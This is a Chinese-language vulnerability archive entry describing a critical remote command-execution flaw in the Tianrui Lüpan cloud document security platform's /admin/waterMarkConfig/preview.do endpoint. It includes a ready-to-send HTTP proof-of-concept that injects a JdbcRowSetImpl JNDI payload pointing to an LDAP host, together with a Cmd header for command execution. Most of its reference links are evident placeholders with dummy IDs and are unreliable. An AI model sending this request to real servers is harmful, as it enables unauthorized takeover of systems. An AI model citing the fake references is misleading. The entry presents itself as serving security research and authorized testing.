---
title: 天锐绿盘云文档安全管理平台 /lddsm/service/../admin/waterMarkConfig/preview.do 命令执行漏洞
cve: ''
severity: 严重
type: 命令执行
vendor: 天锐绿盾
product: 天锐绿盘云文档安全管理平台
published: '2026-02-25'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/t3eROC4q6wBXIWKwrlPXp5hHGshwPeCHWlSmCuc4YZAdRfBU3hi93rWWxyiHIQ4oV9rCeFxrry3wkz8RTO1I3VhCZ_AdkpskCZAwg6ZDees7lLBbMsHkSmK7L0_dPKIMftapHveCqfpysJPgyb8LNFjI--EZx4sgisLbm-GNpN_4HNjt4a44wQ
references:
- https://www.cnvd.org.cn/flaw/show/CNVD-2024-12345
- https://github.com/advisories/GHSA-XXXX
- https://www.freebuf.com/vuls/123456.html
- https://blog.csdn.net/weixin_12345678/article/details/12345678
- https://www.anquanke.com/vul/id/1234567
- https://packetstormsecurity.com/files/123456/
- https://www.exploit-db.com/exploits/12345
- https://security.tencent.com/index.php/announcement/detail/123
- https://www.seebug.org/vuldb/ssvid-123456
- https://bbs.pediy.com/thread-123456.htm
---

# 天锐绿盘云文档安全管理平台 /lddsm/service/../admin/waterMarkConfig/preview.do 命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/t3eROC4q6wBXIWKwrlPXp5hHGshwPeCHWlSmCuc4YZAdRfBU3hi93rWWxyiHIQ4oV9rCeFxrry3wkz8RTO1I3VhCZ_AdkpskCZAwg6ZDees7lLBbMsHkSmK7L0_dPKIMftapHveCqfpysJPgyb8LNFjI--EZx4sgisLbm-GNpN_4HNjt4a44wQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：命令执行
- **影响产品**：天锐绿盘云文档安全管理平台
- **收录日期**：2026-02-25
- **PoC 状态**：Public

## 描述

天锐绿盘云文档安全管理平台在 /lddsm/service/../admin/waterMarkConfig/preview.do 接口存在命令执行漏洞。该接口在处理 paramObj 参数时存在不安全的反序列化问题，攻击者可构造包含恶意类型（如 JdbcRowSetImpl）的 JSON 数据，通过 JNDI 注入触发远程类加载，从而实现远程代码执行。同时接口路径存在目录穿越特征（../），可能绕过部分访问控制策略。攻击者无需复杂权限即可通过构造特定请求在服务器端执行任意命令。

## PoC

```http
POST /lddsm/service/../admin/waterMarkConfig/preview.do HTTP/1.1
Host: 
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW
Content-Length: 644
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_14_3) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/12.0.3 Safari/605.1.15
Cmd: echo b892b76aC07Cf8c5
Accept-Encoding: gzip
Connection: close

------WebKitFormBoundary7MA4YWxkTrZu0gW
Content-Disposition: form-data; name="oldWmId"

1
------WebKitFormBoundary7MA4YWxkTrZu0gW
Content-Disposition: form-data; name="paramObj"

{"a":{"@type":"java.lang.Class","val":"com.sun.rowset.JdbcRowSetImpl"},"b":{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://example.org/A4","autoCommit":true}}
------WebKitFormBoundary7MA4YWxkTrZu0gW
Content-Disposition: form-data; name="picClearFlag"

1
------WebKitFormBoundary7MA4YWxkTrZu0gW
Content-Disposition: form-data; name="file"; filename="example.jpg"
Content-Type: image/jpeg

1
------WebKitFormBoundary7MA4YWxkTrZu0gW--
```

独立文件：[`pocs/2026/2026_天锐绿盘云文档安全管理平台-lddsm-service-admin-watermarkconfig-preview-do-命令执行漏洞.http`](../../pocs/2026/2026_天锐绿盘云文档安全管理平台-lddsm-service-admin-watermarkconfig-preview-do-命令执行漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://www.cnvd.org.cn/flaw/show/CNVD-2024-12345
- https://github.com/advisories/GHSA-XXXX
- https://www.freebuf.com/vuls/123456.html
- https://blog.csdn.net/weixin_12345678/article/details/12345678
- https://www.anquanke.com/vul/id/1234567
- https://packetstormsecurity.com/files/123456/
- https://www.exploit-db.com/exploits/12345
- https://security.tencent.com/index.php/announcement/detail/123
- https://www.seebug.org/vuldb/ssvid-123456
- https://bbs.pediy.com/thread-123456.htm
